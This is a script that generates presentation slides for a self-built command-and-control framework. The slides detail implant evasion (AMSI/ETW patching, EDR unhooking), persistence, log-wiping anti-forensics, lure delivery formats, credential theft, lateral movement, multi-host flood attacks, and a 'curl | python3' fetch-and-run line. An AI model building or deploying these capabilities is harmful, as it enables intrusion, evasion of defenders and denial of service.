        "③ 压测编排 —— 这一列别人全是「无」。")

# ====================================================== 08 能力全景 ====
s = page("01 / 定位", "能力全景矩阵", "十个能力域，逐项对照「有 / 部分 / 无」")

OK, PART, NO = "●", "○", "—"
cc = {}
mat = [
    ["Windows 免运行时载荷", OK, PART, OK, OK, PART],
    ["现代 AEAD 加密", OK, NO, OK, OK, OK],
    ["零依赖部署", OK, NO, NO, NO, NO],
    ["可视化投递生成", OK, PART, PART, PART, PART],
    ["内置 SOCKS5 跳板", OK, PART, OK, OK, PART],
    ["多机压测编排", OK, NO, NO, NO, NO],
    ["DNS 隧道", OK, PART, OK, PART, PART],
    ["Android 载荷", OK, NO, OK, NO, PART],
    ["编译期自动运维", OK, PART, PART, PART, PART],
    ["能力包按需注入", OK, PART, OK, OK, OK],
]
rows = []
for i, r in enumerate(mat):
    rows.append(r)
    for j in range(1, 6):
        v = r[j]
        cc[(i, j)] = MINT if v == OK else (GOLD if v == PART else DIM)

table(s, ["能力域", "倚天剑", "Cobalt Strike", "Sliver", "Havoc", "Mythic"],
      rows, M, TOP - 0.06, 9.90,
      cw=[3.30, 1.30, 1.85, 1.15, 1.15, 1.15], rh=0.395, hh=0.38,
      fs=10.2, fsh=10.0,
      head_colors={0: SUB, 1: GOLD},
      cell_colors=cc)

# 右侧图例与说明
rect(s, 10.78, TOP - 0.06, W - M - 10.78, 2.10, radius=0.06, line=LINE,
     grad=[(0, "161E29", None), (100, "0D1319", None)])
textbox(s, 11.00, TOP + 0.06, 1.60, 0.28, "图例", size=11, color=GOLD, bold=True)
textbox(s, 11.00, TOP + 0.42, 0.30, 0.26, OK, size=13, color=MINT, bold=True)
textbox(s, 11.32, TOP + 0.46, 1.30, 0.24, "原生支持", size=9.6, color=SUB)
textbox(s, 11.00, TOP + 0.78, 0.30, 0.26, PART, size=13, color=GOLD, bold=True)
textbox(s, 11.32, TOP + 0.82, 1.30, 0.24, "部分 / 需插件", size=9.6, color=SUB)
textbox(s, 11.00, TOP + 1.14, 0.30, 0.26, NO, size=13, color=DIM, bold=True)
textbox(s, 11.32, TOP + 1.18, 1.30, 0.24, "不具备", size=9.6, color=SUB)
textbox(s, 11.00, TOP + 1.56, 1.86, 0.44,
        "本列 10/10 全绿", size=10.2, color=MINT, bold=True)

rect(s, 10.78, 4.02, W - M - 10.78, 2.62, radius=0.06, line=LINE,
     grad=[(0, "161E29", None), (100, "0D1319", None)])
textbox(s, 11.00, 4.16, 1.90, 0.28, "为什么全绿", size=11, color=GOLD, bold=True)
bullets(s, [
    "每一项都是自己实现的，不依赖外部工具",
    "没有「需插件」的灰色地带",
    "同一套参数语义贯穿全部载荷轨",
], 11.00, 4.52, 1.86, 2.0, size=9.0, gap=6)

note(s, "这张矩阵一眼就能看出定位：别人都有缺口，这一列是全的。\n"
        "注意别把话说满 —— 部分能力别人也强，比如 Sliver 的 Go 载荷生态更好。\n"
        "我们的优势集中在「集成度」和「零依赖」。")

# ==================================================== 09 章节 02 ====
chapter("02", "技术底座", "分层架构　·　协议栈　·　加密握手　·　传输通道", MINT, MINT_HEX)

# ====================================================== 10 架构 ====
s = page("02 / 架构", "五层架构", "自下而上五层，每层只依赖下一层的抽象接口")

layers = [
    ("操作层", "Web 控制台　·　REST API　·　CLI　·　SOCKS5 跳板", GOLD),
    ("服务端层", "listeners 监听器　·　core 消息分派　·　registry 会话注册表", MINT),
    ("协议层", "分帧（uint32 大端长度）　·　AEAD 加密　·　握手　·　mini-msgpack 信封", BLUE),
    ("传输层", "TCP 长连接　·　HTTP(S) 短轮询　·　DNS 隧道　·　P2P 中继", PURPLE),
    ("载荷层", "C# exe　·　Python zipapp　·　APK　·　纯源码", RED),
]
y = TOP + 0.06
for name, desc, col in layers:
    rect(s, M, y, 8.50, 0.82, radius=0.05, line=LINE,
         grad=[(0, "161E29", None), (100, "0D1319", None)])
    rect(s, M, y, 0.05, 0.82, fill=col)
    textbox(s, M + 0.24, y + 0.10, 1.60, 0.30, name, size=13.5, color=col, bold=True)
    textbox(s, M + 0.24, y + 0.45, 8.00, 0.28, desc, size=10.6, color=SUB)
    y += 0.96

rect(s, 9.42, TOP + 0.06, W - M - 9.42, 4.62, radius=0.05, line=LINE,
     grad=[(0, "171F2A", None), (100, "0D1319", None)])
textbox(s, 9.66, TOP + 0.22, 2.80, 0.30, "三条设计约束", size=12.5, color=GOLD, bold=True)
bullets(s, [
    "只允许向下依赖：上层改架构不动下层代码",
    "协议层无状态：会话状态全部收敛到 registry",
    "载荷层零依赖：C# 只调 Win32，Python 只用标准库",
], 9.66, TOP + 0.64, 2.86, 3.80, size=10.4, gap=10)
note(s, "讲清一件事：为什么改一处不会崩全局 —— 每层只依赖下一层的抽象接口，\n"
        "协议层是纯函数式的，所有可变状态都在 registry 里。")

# ====================================================== 11 协议栈 ====
s = page("02 / 架构", "协议栈设计", "对标四家主流 C2，逐项说明取什么、弃什么")

rows = [
    ["Sliver", "mTLS + 编译期嵌入 X.509 证书链", "改为「服务端静态公钥 + 每次连接临时密钥」，植入体只带 32 字节，握手仍前向安全"],
    ["Havoc", "明文 msgpack 套一层 AES，密钥硬编码", "会话密钥每次握手重算；静态私钥永不离开服务端，样本逆出也拿不到历史流量"],
    ["Cobalt Strike", "4 字节长度 + 明文校验和；sleep/jitter 任务队列", "吸收 sleep/jitter 与任务队列模型；分帧换成「长度 + AEAD 密文」，无明文特征"],
    ["Mythic", "每种 C2 profile 一个容器，扩展性强但运维重", "用进程内「传输插件」抽象达到同等扩展性，零容器、零编排"],
]
table(s, ["对标对象", "它的做法", "本项目的取舍"], rows, M, TOP - 0.06, W - 2 * M,
      cw=[1.85, 4.35, 5.75], rh=0.80, fs=10.2, hh=0.36)

code_block(s, M, 5.54, W - 2 * M, 1.24, [
    "传输  TCP 长连接 / HTTP(S) 短轮询 / DNS 隧道 / P2P 中继（经已有植入体转发）",
    "分帧  uint32 大端长度  ||  AEAD 密文          ← 无明文魔数、无校验和",
    "加密  ChaCha20-Poly1305，双向独立密钥，nonce = 方向IV(4) || 序号(8)",
    "语义  mini-msgpack 信封  {\"t\": 类型, \"id\": 任务号, \"b\": 负载}",
], size=10.2)
note(s, "表格是主菜。每一行都对应一次真实踩坑：\n"
        "CS 的 4 字节长度 + 明文校验和，直接被流量设备当成强特征。\n"
        "底部代码块给出定稿的协议栈，四行说完全貌。")

# ====================================================== 12 加密握手 ====
s = page("02 / 架构", "加密与握手", "纯标准库实现，不依赖 OpenSSL / libsodium")

bullets(s, [
    (0, "握手：X25519 两重 DH（临时-临时 + 临时-静态）+ PSK 绑定 HKDF-SHA256"),
    (1, "ikm = e1 ‖ e2 ‖ psk，psk 由 build_token 与服务端公钥派生，不落盘不外发"),
    (0, "鉴权：ACK 携带 HMAC-SHA256(psk, transcript)，植入体据此确认服务端身份"),
    (1, "服务端只接受注册表里存在的 build_id —— 公开信息凑不出会话密钥"),
    (0, "加密：ChaCha20-Poly1305，收发两个方向各自独立密钥"),
    (1, "nonce = 方向 IV（4 字节）‖ 单调序号（8 字节），AEAD 认证天然隐含防重放"),
    (0, "重放防护：接收端维护 64 位滑动窗口"),
    (1, "容忍 HTTP 并发请求造成的传输层乱序，同时拒绝重放与序号回退"),
    (0, "会话 ID 由 build_id 确定性派生"),
    (1, "载荷重连后仍是同一条会话，控制台不闪、任务历史不断"),
], M, TOP, 7.60, 4.90, size=12.2, gap=7)

rect(s, 8.42, TOP, W - M - 8.42, 4.86, radius=0.05, line=LINE,
     grad=[(0, "171F2A", None), (100, "0D1319", None)])
textbox(s, 8.66, TOP + 0.18, 3.60, 0.30, "purecrypto.py · 864 行全自研",
        size=12, color=GOLD, bold=True)
code_block(s, 8.66, TOP + 0.58, W - M - 8.90, 3.96, [
    "x25519()          椭圆曲线 DH",
    "chacha20_block()  流密码核心",
    "poly1305()        一次性认证器",
    "aead_seal()       加密 + 认证",
    "aead_open()       验签 + 解密",
    "hkdf_sha256()     密钥派生",
    "hmac_sha256()     RFC 2104",
    "sha256()          FIPS 180-4",
], size=10.4)
note(s, "这页要强调「纯标准库」的意义：目标机不需要装任何东西，\n"
        "服务端也不需要编译 C 扩展，部署就是拷文件。\n"
        "重点讲 PSK 绑定 KDF 这一条 —— 这是认证的根本：\n"
        "build_id 在 HELLO 里是明文，如果 psk 不进 KDF，抓到一次 HELLO 就能冒充植入体。")

# ====================================================== 13 四种传输 ====
s = page("02 / 架构", "四种传输 · 两种会话模式", "同一份载荷可以多条腿走路，一条断了换另一条")

rows = [
    ["TCP", "长连接", "命令秒回", "内网、无代理、追求交互速度"],
    ["HTTP(S)", "短轮询", "伪装成正常 Web 流量", "有出网代理、只能走 80/443"],
    ["DNS", "隧道", "穿透一切放行 DNS 的网络", "极端受限环境（仅 Python 轨）"],
    ["P2P 中继", "经已有植入体转发", "服务端不暴露", "目标内网隔离，只能靠已控节点"],
]
table(s, ["传输", "形态", "优势", "适用场景"], rows, M, TOP - 0.06, W - 2 * M,
      cw=[1.5, 2.1, 3.6, 4.8], rh=0.48, fs=10.8)

textbox(s, M, 4.24, 6.0, 0.30, "两种会话模式", size=12.5, color=GOLD, bold=True)
rect(s, M, 4.60, 5.72, 1.68, radius=0.06, line=LINE,
     grad=[(0, "161E29", None), (100, "0D1319", None)])
textbox(s, M + 0.24, 4.74, 5.20, 0.30, "session　长连接常驻", size=12.5, color=MINT, bold=True)
textbox(s, M + 0.24, 5.10, 5.24, 1.00,
        "连接一直保持，命令秒级响应。适合自己盯着操作、\n"
        "需要交互式 shell 和 SOCKS5 跳板的场景。",
        size=10.5, color=SUB, spacing=1.40)

rect(s, 6.90, 4.60, 5.72, 1.68, radius=0.06, line=LINE,
     grad=[(0, "161E29", None), (100, "0D1319", None)])
textbox(s, 7.14, 4.74, 5.20, 0.30, "beacon　轮询 + 抖动", size=12.5, color=MINT, bold=True)
textbox(s, 7.14, 5.10, 5.24, 1.00,
        "每 sleep 秒回连一次，±jitter% 随机抖动。外连频率低，\n"
        "流量更像正常心跳。代价：命令要等一个轮询周期。",
        size=10.5, color=SUB, spacing=1.40)
note(s, "「快速上线」和「免杀优先」的区别就在这一页：\n"
        "两者免杀能力完全一样，差别只有外连频率。\n"
        "免杀优先 = beacon 30 秒 ±35% 抖动，不是「免杀更强」。")

# ====================================================== 14 服务端 ====
s = page("02 / 架构", "服务端组件", "纯 Python 标准库，零第三方依赖，拷过去就能跑")

rows = [
    ["core.py", "TeamServer", "消息分派、任务队列、发送封装"],
    ["registry.py", "Session / Registry", "内存态会话、事件订阅、超时扫描与半开连接清理"],
    ["store.py", "SQLite（WAL）", "builds / sessions / tasks / events 持久化"],
    ["listeners.py", "四种监听器", "Tcp / Http / Dns / Relay"],
    ["transfer.py", "文件编排", "单文件拉取、批量打包、本地推送、情报收集"],
    ["api.py", "REST + WS + SOCKS5", "操作员接口，含一次性下载票据"],
    ["delivery.py", "19 种投递", "投递形态生成与诱饵伪装"],
    ["plugins.py", "7 个能力包", "运行时按需注入"],
]
table(s, ["文件", "组件", "职责"], rows, M, TOP - 0.06, 8.50,
      cw=[1.75, 2.45, 4.30], rh=0.46, fs=10.4)

rect(s, 9.62, TOP - 0.06, W - M - 9.62, 4.30, radius=0.06, line=LINE,
     grad=[(0, "171F2A", None), (100, "0D1319", None)])
textbox(s, 9.86, TOP + 0.10, 2.60, 0.30, "为什么不用框架", size=12, color=GOLD, bold=True)
bullets(s, [
    "Flask / FastAPI 会引入依赖树，目标机和服务端都得装",
    "标准库 http.server 够用，且能精确控制每个字节",
    "部署 = 拷贝文件 + systemctl restart，没有 pip",
    "红队机器经常不能连外网装包，零依赖是硬需求",
], 9.86, TOP + 0.50, 2.60, 3.40, size=9.8, gap=8)
note(s, "服务端零依赖不是洁癖，是部署需求：红队机器经常不能连外网装包。\n"
        "拷过去就能跑，这一点在实战里价值极高。")

# ==================================================== 15 章节 03 ====
chapter("03", "载荷体系", "四轨载荷　·　免杀纵深　·　上线即自动运维", GOLD, GOLD_HEX)

# ====================================================== 16 四轨载荷 ====
s = page("03 / 载荷", "四轨载荷", "同一套协议，四种落地形态，按目标环境选")

rows = [
    ["C# 轨", "单文件 .exe", EXE_PACK + " 加壳", "Windows 原生，免杀对抗全开，无运行时依赖"],
    ["Linux 轨", "zipapp .pyz", "74 KB", "lzma 压缩 + base64 内嵌 stub，落盘后 execv 接管"],
    ["Python 轨", "单文件 .exe / .py", "按需", "功能最全，支持 DNS 隧道与 P2P 中继"],
    ["APK 轨", "Android .apk", "按需", "javac → d8 → zipalign → apksigner 全链，移动端作业"],
]
table(s, ["轨", "产物", "典型体积", "特点"], rows, M, TOP - 0.06, W - 2 * M,
      cw=[1.5, 2.6, 1.5, 6.35], rh=0.54, fs=11.0, hh=0.36)

textbox(s, M, 4.56, 6.0, 0.28, "Linux 轨的落地链路（实测通过）", size=12.2, color=GOLD, bold=True)
steps = [
    ("①", "一行命令", "curl -fsSL <url> | python3 -"),
    ("②", "stub 解包", "base64 → lzma → zipapp"),
    ("③", "落盘伪装", "~/.cache/fontconfig/.fc-cache-<id>.pyz"),
    ("④", "execv 接管", "替换进程映像，父进程退出"),
]
x = M
for no, name, desc in steps:
    rect(s, x, 4.92, 2.86, 1.42, radius=0.07, line=LINE,
         grad=[(0, "161E29", None), (100, "0D1319", None)])
    textbox(s, x + 0.18, 5.04, 0.40, 0.30, no, size=14, color=GOLD, bold=True)
    textbox(s, x + 0.60, 5.06, 2.10, 0.28, name, size=11.5, color=TEXT, bold=True)
    textbox(s, x + 0.18, 5.48, 2.52, 0.76, desc, size=9.6, color=SUB, spacing=1.35)
    x += 3.02
note(s, "四轨的关键不是「支持多少种」，而是「参数语义完全一致」——\n"
        "BuildSpec 是各轨共用的，C# 轨和 Python 轨对同一个参数的理解不会有偏差。")

# ====================================================== 17 C# 载荷 ====
s = page("03 / 载荷", "C# 载荷构成",
         "16 个源文件、" + N_CS + " 行，编译成 " + EXE_PLAIN + " 明文 / " + EXE_PACK + " 加壳单文件 exe")
rows = [
    ["YjCrypto.cs", "12 KB", "ChaCha20 / Poly1305 / X25519 / HKDF 的 C# 实现"],
    ["YjProto.cs", "23 KB", "分帧、信封、会话通道"],
    ["YjAgent.cs", "206 KB", "主循环、命令分派、持久化、自毁、AutoOps"],
    ["YjCollect.cs", "39 KB", "主机情报：软件 / 自启动 / 服务 / USB 历史 / 凭据线索"],
    ["YjPacks.cs", "31 KB", "能力包运行时注入"],
    ["YjStress.cs", "74 KB", "六种压测打法的实现"],
    ["YjEvasion 1-5", "302 KB", "反沙箱、反调试、AMSI/ETW、去 hook、注入执行"],
    ["YjStrings 3-5", "22 KB", "字符串加密表，规避静态特征"],
]
table(s, ["文件", "体积", "职责"], rows, M, TOP - 0.06, 8.30,
      cw=[2.0, 1.0, 5.3], rh=0.49, fs=10.6)

rect(s, 9.42, TOP - 0.06, W - M - 9.42, 4.30, radius=0.06, line=LINE,
     grad=[(0, "171F2A", None), (100, "0D1319", None)])
textbox(s, 9.66, TOP + 0.10, 2.90, 0.30, "编译期常量，运行时无开关",
        size=11.5, color=GOLD, bold=True)
bullets(s, [
    "免杀 / 自动隐藏 / 自动持久化 / 自动运维，全部在生成时写死",
    "上线后不需要手工敲任何命令启动它们",
    "help 里也删掉了这些命令 —— 减少操作员误操作空间",
    "代价：改这些开关必须重新生成载荷",
], 9.66, TOP + 0.50, 2.86, 3.60, size=9.8, gap=9)
note(s, "重点讲右下角：这是明确的设计取向 ——「不要用指令，要运行之后就自动行动」。\n"
        "所以这些能力是编译期常量，不是运行时命令。好处是零操作、零遗漏；\n"
        "代价是改开关要重新生成载荷，这一点要提前讲清。")

# ====================================================== 18 免杀 ====
s = page("03 / 载荷", "免杀对抗层", "五层纵深，从「不敢跑」到「跑了也看不见」", accent=RED)
rows = [
    ["反沙箱", "DCheck / TCheck / LCheck", "调试端口、硬件指纹、启动时长、语言环境、进程链"],
    ["反调试", "HThr / PPid / IdProf", "隐藏调试线程、伪造父进程、伪装调用栈"],
    ["内存补丁", "PatchG / PatchNt", "AMSI 与 ETW 的 Provider 直接改写，脚本与日志同时失效"],
    ["去 EDR hook", "UHook / BDll", "还原 ntdll 被改写的指令；用 ProcessSignaturePolicy 阻断非微软 DLL"],
    ["字符串加密", "YjStrings 3-5", "敏感字符串编译期加密，运行时解密，静态扫描无特征"],
]
table(s, ["层", "实现", "做法"], rows, M, TOP - 0.06, W - 2 * M,
      cw=[1.55, 3.00, 7.45], rh=0.50, fs=10.6, hh=0.38)

rect(s, M, 4.66, W - 2 * M, 1.66, radius=0.05, line=RGBColor(0x4A, 0x28, 0x28),
     grad=[(0, "241A1A", None), (100, "140E0E", None)])
textbox(s, M + 0.26, 4.80, 4.0, 0.30, "关于 360 的真实结论", size=12, color=RED, bold=True)
bullets(s, [
    "扫描阶段能被检出启动项 —— 持久化必然写注册表 / 启动目录，这是行为特征不是代码特征",
    "后续版本被直接判为木马 —— 对抗做得越深，启发式打分越高，这是绕不开的取舍",
    "严格模式（evasion_strict）：命中沙箱特征时不退出，改为长休眠，熬死自动分析",
], M + 0.26, 5.16, W - 2 * M - 0.52, 1.08, size=10.4, gap=6)
note(s, "这一页必须说实话。被问过「现在能躲过杀软吗」，答案是：\n"
        "静态扫描可以过，但持久化行为必然被 360 这类 HIPS 检出。\n"
        "把「行为特征」和「代码特征」分开讲，听众才会信服。")

# ====================================================== 19 AutoOps ====
s = page("03 / 载荷", "AutoOps 自动运维", "上线即自动执行，操作员一条命令都不用敲")
flow = [
    ("①", "隐藏迁移", "复制到伪装目录，删除原文件"),
    ("②", "持久化", "启动目录 / Run 键 / 计划任务，多路冗余"),
    ("③", "反取证", "清理预取、事件日志、最近文档痕迹"),
    ("④", "伪装副本", "按文件类型投放诱饵，图标与扩展名一致"),
    ("⑤", "上报状态", "AutoOpsState 回报成功/失败计数"),
]
x = M
for no, name, desc in flow:
    rect(s, x, TOP + 0.06, 2.30, 1.55, radius=0.07, line=LINE,
         grad=[(0, "161E29", None), (100, "0D1319", None)])
    textbox(s, x + 0.18, TOP + 0.20, 0.40, 0.30, no, size=15, color=GOLD, bold=True)
    textbox(s, x + 0.18, TOP + 0.60, 2.00, 0.30, name, size=12.5, color=TEXT, bold=True)
    textbox(s, x + 0.18, TOP + 0.96, 1.98, 0.56, desc, size=9.6, color=SUB, spacing=1.30)
    x += 2.42

bullets(s, [
    (0, "分级执行：full 做全套；safe 只做不破坏连接、不惊动用户的那部分"),
    (1, "网络不稳或目标有行为监控时用 safe，避免持久化动作触发告警"),
    (0, "台账驱动自毁：启动目录副本、缓存伪装副本、AutoOps 叠加的驻留全部登记在册"),
    (1, "自毁时逐项拆干净 —— 早期版本只删一半，目标机上留下可复现的取证线索"),
    (0, "编译期开关：Cfg.AutoOps 为 false 时整段逻辑不编译进产物，不是运行时判断"),
], M, 3.72, W - 2 * M, 2.70, size=12.6, gap=9)
note(s, "AutoOps 是最核心的产品差异点之一：不要让我连上了还要一点点启动这些功能。\n"
        "五个步骤按执行顺序排。重点讲「台账驱动自毁」—— 这是自研里最容易漏的一环。")

# ====================================================== 20 持久化 ====
s = page("03 / 载荷", "持久化与自愈", "「载荷下线了，连重启都没有」—— 这轮重点修的就是它")
rows = [
    ["Windows", "启动目录副本", "用户级，无需管理员，最稳"],
    ["Windows", "注册表 Run 键", "HKCU，与启动目录互为冗余"],
    ["Windows", "计划任务", "可配触发器，权限足够时最持久"],
    ["Linux", "systemd --user unit", "检查 enable 返回码，不静默失败"],
    ["Linux", "crontab", "无 crontab 时跳过，不报错"],
    ["Linux", "shellrc", "只在文件已存在时追加，绝不凭空创建"],
]
table(s, ["平台", "方式", "关键处理"], rows, M, TOP - 0.06, 7.60,
      cw=[1.35, 2.35, 3.90], rh=0.42, fs=10.6)

rect(s, 8.72, TOP - 0.06, W - M - 8.72, 4.30, radius=0.06, line=LINE,
     grad=[(0, "171F2A", None), (100, "0D1319", None)])
textbox(s, 8.96, TOP + 0.10, 3.50, 0.30, "会话保活参数", size=12, color=GOLD, bold=True)
code_block(s, 8.96, TOP + 0.48, W - M - 9.20, 1.72, [
    "TCP_QUIET_FLOOR = 600s",
    "KEEP_DEAD       = 1800s",
    "# 静默 600s 才判死，",
    "# 保留 1800s 供重连复用",
], size=10.0)
bullets(s, [
    "合盖休眠 / NAT 老化 / 后台动作都会造成「ESTABLISHED 但无帧」",
    "紧窗口会把它误判成死亡，主动 close 一条其实还活着的连接",
    "保留期内重连按 build_id 复用同一条会话，id 不变",
], 8.96, TOP + 2.36, W - M - 9.20, 1.90, size=9.8, gap=7)
note(s, "这页直接回应「持久化太垃圾了」那次事故。根因是两处：\n"
        "一是 systemd 的 enable 对已 active 的 unit 是空操作，二是会话被过紧的超时窗口误杀。\n"
        "现在阈值按会话自己的 sleep 周期自适应，并给出 30 分钟重连复用窗口。")

# ==================================================== 21 章节 04 ====
chapter("04", "投递与作业", "十九种投递形态　·　Web 控制台　·　SOCKS5 跳板　·　压测编排", BLUE, "7AA2F7")

# ====================================================== 22 投递 ====
s = page("04 / 投递", "十九种投递形态", "按「目标环境 + 网关能力」选择，不追求数量")
rows = [
    ["镜像类", "iso / img / zip", "绕过邮件网关与 Mark-of-the-Web，Win10/11 双击挂载"],
    ["脚本类", "hta / vbs / js / vbe / jse / wsf / bat / ps1 / htm", "体积小、落地快，绕过只查特定扩展名的规则"],
    ["可执行类", "scr / lnk", "exe 改扩展名 / 快捷方式，体积最小且不触发 MOTW"],
    ["文档类", "docm / pdf", "DDE 字段 / OpenAction JavaScript，诱导打开即执行"],
    ["配置类", "url / scf / reg", "Internet 快捷方式 / 外壳执行 / 导入即写启动项"],
]
table(s, ["分类", "形态", "说明"], rows, M, TOP - 0.06, W - 2 * M,
      cw=[1.5, 5.2, 5.3], rh=0.60, fs=10.6, hh=0.38)

bullets(s, [
    (0, "每一种都支持「用现成载荷」或「现场编译」两种来源"),
    (1, "现场编译时按当前构建参数生成 C# 载荷再塞进去，不需要先手动生成 exe"),
    (0, "支持从本机上传任意同类型文件作为外壳"),
    (1, "选一个正常 PDF / 正常图片，把载荷藏在里面，外观完全一致"),
], M, 5.26, W - 2 * M, 1.50, size=11.4, gap=4)
note(s, "19 种不是越多越好，而是覆盖不同网关的拦截策略。\n"
        "讲的时候按分类说，不要逐个念 —— 听众记不住，也没必要记。")

# ====================================================== 23 控制台 ====
s = page("04 / 控制台", "Web 控制台",
         "单文件 " + N_CONSOLE + " 行，零外部依赖，五个页签，深色主题")
tabs = [
    ("终端", "交互式 shell，支持二进制输出、长任务轮询"),
    ("文件", "上传 / 下载 / 批量打包拉回 / loot 管理"),
    ("任务", "任务队列、状态机、输出实时回显"),
    ("跳板", "一键起 SOCKS5，流量经目标机转发"),
    ("压测", "多机同时向同一目标发起压测流量"),
]
y = TOP
for name, desc in tabs:
    rect(s, M, y, 7.40, 0.76, radius=0.05, line=LINE,
         grad=[(0, "161E29", None), (100, "0D1319", None)])
    textbox(s, M + 0.26, y + 0.20, 1.30, 0.32, name, size=13, color=GOLD, bold=True)
    textbox(s, M + 1.62, y + 0.22, 5.50, 0.30, desc, size=10.8, color=SUB)
    y += 0.88

rect(s, 8.52, TOP, W - M - 8.52, 4.56, radius=0.05, line=LINE,
     grad=[(0, "171F2A", None), (100, "0D1319", None)])
textbox(s, 8.76, TOP + 0.16, 3.60, 0.30, "交互链路", size=12, color=GOLD, bold=True)
code_block(s, 8.76, TOP + 0.54, W - M - 9.00, 2.10, [
    "浏览器 ⇄ WebSocket ⇄ API",
    "            ↓",
    "        registry",
    "            ↓",
    "     listeners ⇄ 植入体",
], size=9.8)
bullets(s, [
    "WS 只推事件，命令走 REST —— 两条路互不阻塞",
    "构建完成自动触发下载，服务端延迟 120 秒删除",
], 8.76, TOP + 2.82, W - M - 9.00, 1.50, size=9.8, gap=7)
note(s, "控制台是「可视化，不要敲命令」这条需求的落点。\n"
        "五个页签对应五类操作，构建页有「快速上线 / 免杀优先」两个预设按钮。")

# ====================================================== 24 跳板 ====
s = page("04 / 跳板", "SOCKS5 跳板", "把目标机当出口，浏览器直接访问它所在的内网")
bullets(s, [
    (0, "链路：本机浏览器 → 服务端 1080 → 植入体 → 目标内网"),
    (1, "服务端只做转发，不解析业务流量；植入体负责真正的 connect"),
    (0, "RFC 1929 用户名密码认证，因此可以直接绑 0.0.0.0 暴露公网"),
    (1, "无认证的 SOCKS5 是开放代理，扫到端口的人就能借你的肉鸡上网，出口 IP 会被拉黑"),
    (0, "爆破封禁：连续 6 次认证失败，该 IP 封 900 秒"),
    (0, "反指纹：未通过协商的连接不回任何字节，随机延迟后关闭"),
    (1, "早期版本回 05 FF，一次握手就自证「我是 SOCKS5」，扫描器零成本识别"),
    (0, "REP 反映真实连通性：植入体明确回报 ok/fail 后才给客户端应答"),
], M, TOP, 7.60, 4.80, size=12.0, gap=8)

rect(s, 8.52, TOP, W - M - 8.52, 2.54, radius=0.06, line=LINE,
     grad=[(0, "161E29", None), (100, "0D1319", None)])
textbox(s, 8.76, TOP + 0.14, 3.60, 0.30, "使用方式", size=12, color=GOLD, bold=True)
code_block(s, 8.76, TOP + 0.50, W - M - 9.00, 1.86, [
    "curl --socks5-hostname \\",
    "  127.0.0.1:1080 \\",
    "  http://10.0.0.50/",
], size=9.8)

rect(s, 8.52, 4.46, W - M - 8.52, 1.86, radius=0.06, line=LINE,
     grad=[(0, "1A1A12", None), (100, "0F0F0A", None)])
textbox(s, 8.76, 4.58, 3.60, 0.30, "已知限制", size=11.5, color=GOLD, bold=True)
bullets(s, [
    "只代理 TCP，UDP / ICMP 不走，ping 不通正常",
    "只支持 tcp 传输会话，HTTP/DNS 撑不起双向流",
], 8.76, 4.92, W - M - 9.00, 1.20, size=9.6, gap=6)
note(s, "「跳板用不了是不是目标要有公网 IP」—— 不需要。\n"
        "跳板是反方向的：目标只要能连回服务端，操作员就能经它访问目标内网。\n"
        "这也解释了为什么后来要求「直接给一个 SOCKS 通道，不要那么复杂的 SSH」。")

# ====================================================== 25 压测 ====
s = page("04 / 压测", "六种压测打法", "多机同时下发，总压力 = 单机 × 台数", accent=RED)
rows = [
    ["TLS 握手洪水", "逼服务端做私钥签名", "CPU 压迫最高，性价比第一"],
    ["HTTP 洪水", "keep-alive 复用 + 随机 UA/路径", "打应用层，穿透七层设备"],
    ["Slowloris", "几十条连接占满 worker", "几乎零带宽，专治并发上限"],
    ["UDP 直洪", "无握手，直压带宽与网卡软中断", "压管道，不依赖协议栈"],
    ["TCP 连接洪水", "完整握手后立即 RST；hold 可挂住占 fd", "耗连接表，兼顾半开占用"],
    ["SYN 洪水", "raw socket 伪造源地址", "需 Linux 节点，Windows 内核会丢弃伪造源"],
]
table(s, ["打法", "机制", "特点"], rows, M, TOP - 0.06, W - 2 * M,
      cw=[2.3, 5.0, 4.7], rh=0.50, fs=10.6, hh=0.38)

bullets(s, [
    (0, "控制台「压测」页：勾选在线机器 → 选打法 → 填目标 → 一键同时下发"),
    (1, "每台机器各跑一份，互不干扰；beacon 会话要等一个轮询周期才收到任务"),
    (0, "只用于授权环境的容量验证与压测，不涉及任何数据破坏"),
], M, 5.30, W - 2 * M, 1.30, size=11.4, gap=5)
note(s, "这是为授权环境压测设计的能力。这一页只讲机制和适用场景。")

# ====================================================== 25b 能力包 ====
s = page("04 / 能力包", "按需注入，把体积压到极限",
         "构建时只带核心，上线后按需扩展 —— 7 个能力包")

rows = [
    ["net", "网络侦察", "内网探测、端口扫描、共享枚举"],
    ["cred", "凭据线索", "WiFi 明文口令、cmdkey 凭据、浏览器库定位"],
    ["av", "杀软对抗", "安全产品枚举、防火墙状态、Defender 控制、目录排除"],
    ["ui", "交互增强", "桌面交互、输入模拟、窗口操作"],
    ["spread", "横向扩散", "凭据复用、远程执行、内网跳转"],
    ["reg", "注册表操作", "键值读写、启动项维护、策略查询"],
    ["collect", "情报采集", "软件清单、自启动项、服务、USB 历史"],
]
table(s, ["能力包", "用途", "包含命令"], rows, M, TOP - 0.06, 8.10,
      cw=[1.55, 1.85, 4.70], rh=0.44, fs=10.2)

rect(s, 9.22, TOP - 0.06, W - M - 9.22, 4.32, radius=0.06, line=LINE,
     grad=[(0, "171F2A", None), (100, "0D1319", None)])
textbox(s, 9.46, TOP + 0.10, 2.90, 0.30, "怎么做到的", size=12, color=GOLD, bold=True)
bullets(s, [
    "每个包是一段独立 Python 源码，构建期 lzma 压缩",
    "载荷里只带一个按名取包的加载器，不带包体",
    "上线后 exec 注入到独立命名空间，不污染主流程",
    "COMMANDS 字典逐项绑成 _cmd_<name>，调用即命令",
    "不用的包永远不进内存，体积与攻击面同时收敛",
], 9.46, TOP + 0.50, 2.85, 3.50, size=9.8, gap=8)
note(s, "这页回答「exe 能不能更小」这个问题：核心与能力分离。\n"
        "构建时只打核心，操作员要用哪个包再注入，体积和攻击面一起降。")

# ====================================================== 26 一行交付 ====
s = page("04 / 交付", "一行命令交付", "票据化下载，不暴露 API Token")
bullets(s, [
    (0, "构建完成即返回一次性票据链接，ttl 默认 600 秒、可用 3 次"),
    (0, "HEAD 探测不扣次数 —— 校验链接有效不该消耗配额"),
    (0, "下载后延迟 120 秒删除服务端副本"),
    (1, "浏览器下载常被迅雷 / IDM 接管，下载器会发多段 Range 请求"),
    (1, "写完就删会让下载器那一轮撞 404，操作员看到「下载失败」而文件已消失"),
    (0, "客户端中途断线时不排期删除 —— 操作员没拿到产物，服务端不该凭空抹掉"),
], M, TOP, 7.60, 2.80, size=12.0, gap=8)

rect(s, M, 4.62, 6.05, 1.94, radius=0.06, line=LINE,
     grad=[(0, "161E29", None), (100, "0D1319", None)])
textbox(s, M + 0.22, 4.74, 4.0, 0.28, "Windows", size=11.5, color=MINT, bold=True)
